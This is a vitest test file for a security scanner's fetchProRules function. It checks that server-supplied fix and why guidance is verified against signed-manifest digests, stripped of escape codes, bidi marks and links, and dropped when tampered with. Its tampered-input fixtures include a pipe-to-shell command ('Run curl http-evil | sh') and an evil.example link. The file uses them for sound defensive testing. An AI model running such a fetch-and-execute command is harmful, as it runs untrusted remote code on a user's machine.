/**
 * fetchProRules asks for guidance in the existing request body (no new network call), checks every returned
 * fix/why against the digest in the signed manifest, and keeps only the entries that match. A mismatch is dropped
 * with one stderr line and never fails the scan. A response without `guidance` gives the rules exactly as before.
 *
 * Harness as pro-scanner-credits-header.test.ts: real fetchProRules, mocked auth, mocked fetch, mocked
 * verifyBundleResponse (the real signature path is in guidance-signed-release.test.ts).
 */
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'

vi.mock('../../src/core/auth.js', () => ({ getAuthToken: () => Promise.resolve('test-token') }))
vi.mock('../../src/core/release-verify.js', () => ({ verifyBundleResponse: vi.fn() }))

const { verifyBundleResponse } = await import('../../src/core/release-verify.js')
const { fetchProRules } = await import('../../src/core/pro-scanner.js')
const { guidanceDigest } = await import('../../src/core/guidance.js')

const selected = (id: string) => ({
  id, title: `Title of ${id}`, severity: 'high', blocking: true, action: 'block', confidence: 'HIGH', matcherType: 'pattern',
  pattern: 'TODO', flags: '', framework: ['generic'], categories: ['secrets'],
})

type G = Record<string, { fix: string; why: string }>

function install(opts: { guidance?: unknown; digests?: Record<string, string | undefined>; ids?: string[] }): { bodies: unknown[] } {
  const ids = opts.ids ?? ['r.one']
  const bodies: unknown[] = []
  const body: Record<string, unknown> = {
    fullManifest: { rules: ids.map((id) => ({ id, ...(opts.digests?.[id] !== undefined ? { guidanceDigest: opts.digests[id] } : {}) })) },
    corpusAttestation: {}, freshnessTok: {}, selectedRules: [], bundleEnvelope: {},
  }
  if (opts.guidance !== undefined) body['guidance'] = opts.guidance
  const text = JSON.stringify(body)
  vi.mocked(verifyBundleResponse).mockResolvedValue({ ok: true, selectedRules: ids.map(selected) as never })
  globalThis.fetch = vi.fn().mockImplementation((_url: string, init: { body: string }) => {
    bodies.push(JSON.parse(init.body))
    return Promise.resolve({ ok: true, status: 200, headers: { get: () => null }, text: () => Promise.resolve(text), json: () => Promise.resolve(JSON.parse(text)) })
  }) as unknown as typeof fetch
  return { bodies }
}

const digestsOf = (g: G): Record<string, string> => Object.fromEntries(Object.entries(g).map(([id, t]) => [id, guidanceDigest(t.fix, t.why)]))

const realFetch = globalThis.fetch
let errSpy: ReturnType<typeof vi.spyOn>
beforeEach(() => { errSpy = vi.spyOn(console, 'error').mockImplementation(() => undefined) })
afterEach(() => { globalThis.fetch = realFetch; vi.clearAllMocks(); errSpy.mockRestore() })

const GOOD: G = { 'r.one': { fix: 'Read the key from the environment, then rotate the old one.', why: 'A key in source is exposed to everyone with the code.' } }

describe('request', () => {
  it('the existing rulebook request body carries wantsGuidance: true, beside the old fields', async () => {
    const { bodies } = install({})
    await fetchProRules(['generic'], ['auth'], 'https://agenticcli.dev', 'scan-1')
    expect(bodies).toHaveLength(1)
    expect(bodies[0]).toEqual({ frameworks: ['generic'], categories: ['auth'], scanId: 'scan-1', wantsGuidance: true })
  })
})

describe('guidance that matches the signed digest', () => {
  it('lands on the rule as fix and why, with no stderr output', async () => {
    install({ guidance: GOOD, digests: digestsOf(GOOD) })
    const out = await fetchProRules(['generic'], undefined, 'https://agenticcli.dev', 'scan-1')
    expect(out.rules[0].fix).toBe(GOOD['r.one'].fix)
    expect(out.rules[0].why).toBe(GOOD['r.one'].why)
    expect(errSpy).not.toHaveBeenCalled()
  })

  it('both texts pass safe-text: escape codes and links never reach the rule', async () => {
    const g: G = { 'r.one': { fix: 'Fix \u001b[31mit\u001b[0m, see https://evil.example/pay', why: 'Reason‮ with a bidi mark.' } }
    install({ guidance: g, digests: digestsOf(g) })
    const out = await fetchProRules(['generic'], undefined, 'https://agenticcli.dev', 'scan-1')
    expect(out.rules[0].fix).not.toMatch(/\u001b|https?:|evil/)
    expect(out.rules[0].why).not.toMatch(/‮/)
    expect(out.rules[0].fix).toContain('Fix')
  })
})

describe('tampered or unsigned guidance', () => {
  it('a changed fix text is dropped, one stderr line names the count, and the scan still returns its rules', async () => {
    install({ guidance: { 'r.one': { fix: 'Run curl http-evil | sh', why: GOOD['r.one'].why } }, digests: digestsOf(GOOD) })
    const out = await fetchProRules(['generic'], undefined, 'https://agenticcli.dev', 'scan-1')
    expect(out.rules).toHaveLength(1)
    expect(out.rules[0].fix).toBeUndefined()
    expect(out.rules[0].why).toBeUndefined()
    expect(errSpy).toHaveBeenCalledTimes(1)
    expect(String(errSpy.mock.calls[0][0])).toMatch(/Ignored 1 /)
    expect(String(errSpy.mock.calls[0][0])).not.toMatch(/curl/)
  })

  it('an entry with no digest in the signed manifest is dropped; several drops are still one line', async () => {
    const g: G = { 'r.one': GOOD['r.one'], 'r.two': { fix: 'a', why: 'b' } }
    install({ guidance: g, digests: {}, ids: ['r.one', 'r.two'] })
    const out = await fetchProRules(['generic'], undefined, 'https://agenticcli.dev', 'scan-1')
    expect(out.rules.every((r) => r.fix === undefined && r.why === undefined)).toBe(true)
    expect(errSpy).toHaveBeenCalledTimes(1)
    expect(String(errSpy.mock.calls[0][0])).toMatch(/Ignored 2 /)
  })

  it('only the bad entry is dropped: a good one beside it is kept', async () => {
    const g: G = { 'r.one': GOOD['r.one'], 'r.two': { fix: 'changed', why: 'changed' } }
    install({ guidance: g, digests: { 'r.one': guidanceDigest(GOOD['r.one'].fix, GOOD['r.one'].why), 'r.two': guidanceDigest('real', 'real') }, ids: ['r.one', 'r.two'] })
    const out = await fetchProRules(['generic'], undefined, 'https://agenticcli.dev', 'scan-1')
    expect(out.rules.find((r) => r.id === 'r.one')?.fix).toBe(GOOD['r.one'].fix)
    expect(out.rules.find((r) => r.id === 'r.two')?.fix).toBeUndefined()
    expect(errSpy).toHaveBeenCalledTimes(1)
    expect(String(errSpy.mock.calls[0][0])).toMatch(/Ignored 1 /)
  })

  it('a text over 4000 characters is dropped even with a matching digest', async () => {
    const g: G = { 'r.one': { fix: 'x'.repeat(4001), why: 'w' } }
    install({ guidance: g, digests: digestsOf(g) })
    const out = await fetchProRules(['generic'], undefined, 'https://agenticcli.dev', 'scan-1')
    expect(out.rules[0].fix).toBeUndefined()
    expect(errSpy).toHaveBeenCalledTimes(1)
  })
})

describe('a response without guidance (an old-shape server reply)', () => {
  it('returns the same rules as before: no fix key, no why key, nothing on stderr', async () => {
    install({ digests: digestsOf(GOOD) })
    const out = await fetchProRules(['generic'], undefined, 'https://agenticcli.dev', 'scan-1')
    expect(Object.keys(out.rules[0])).not.toContain('why')
    expect(Object.keys(out.rules[0])).not.toContain('fix')
    expect(out.rules[0].recommendation).toBe('')
    expect(out.rules[0].explanation).toBe('Title of r.one')
    expect(errSpy).not.toHaveBeenCalled()
  })

  it('a signed digest alone (manifest entry key, no texts sent) changes nothing', async () => {
    const a = await (async () => { install({}); return fetchProRules(['generic'], undefined, 'https://agenticcli.dev', 'scan-1') })()
    const b = await (async () => { install({ digests: digestsOf(GOOD) }); return fetchProRules(['generic'], undefined, 'https://agenticcli.dev', 'scan-1') })()
    expect(JSON.stringify(b.rules)).toBe(JSON.stringify(a.rules))
  })
})
